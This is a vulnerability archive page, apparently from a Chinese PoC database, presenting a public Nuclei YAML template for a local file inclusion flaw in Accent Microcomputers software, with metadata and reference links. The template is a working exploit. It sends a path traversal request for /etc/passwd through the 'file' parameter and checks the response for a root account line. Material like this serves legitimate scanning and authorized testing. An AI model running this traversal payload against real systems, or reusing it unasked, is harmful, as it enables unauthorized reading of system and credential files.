---
title: 'accent-microcomputers-lfi: Accent Microcomputers LFI'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Accent Microcomputers
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/accent-microcomputers-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_hrwY5fwrw2MaOyyUT3nvqzPtXEL_VBL40zNrechHyTSsoe7dfj_SkAhb0f6Z5odoN3NtZPHs7vbTSe3zeg
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/accent-microcomputers-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/accent-microcomputers-lfi.yaml
- https://s4e.io/tools/accent-microcomputers-local-file-inclusion
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/accent-microcomputers-lfi.yaml
---

# accent-microcomputers-lfi: Accent Microcomputers LFI

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_hrwY5fwrw2MaOyyUT3nvqzPtXEL_VBL40zNrechHyTSsoe7dfj_SkAhb0f6Z5odoN3NtZPHs7vbTSe3zeg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Accent Microcomputers
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A local file inclusion vulnerability in Accent Microcomputers offerings could allow remote attackers to retrieve password files.

## PoC

```yaml
id: accent-microcomputers-lfi

info:
  name: Accent Microcomputers LFI
  author: 0x_Akoko
  severity: high
  description: A local file inclusion vulnerability in Accent Microcomputers offerings could allow remote attackers to retrieve password files.
  reference:
    - https://cxsecurity.com/issue/WLB-2018050036
    - http://www.accent.com.pl
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: microcomputers,accent,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?id=50&file=../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c9d5f1b20b7c28c6c100f9dad7a34b6f8c436d8cbb28a869faafee49c0ca1aa0022100b1478fde6e5f839d5bab43b5854dd0c8ce232d6bf61ce3c1908936292775c177:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_accent-microcomputers-lfi-accent-microcomputers-lfi.yaml`](../../pocs/2025/2025_accent-microcomputers-lfi-accent-microcomputers-lfi.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/accent-microcomputers-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/accent-microcomputers-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/accent-microcomputers-lfi.yaml
- https://s4e.io/tools/accent-microcomputers-local-file-inclusion
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/accent-microcomputers-lfi.yaml
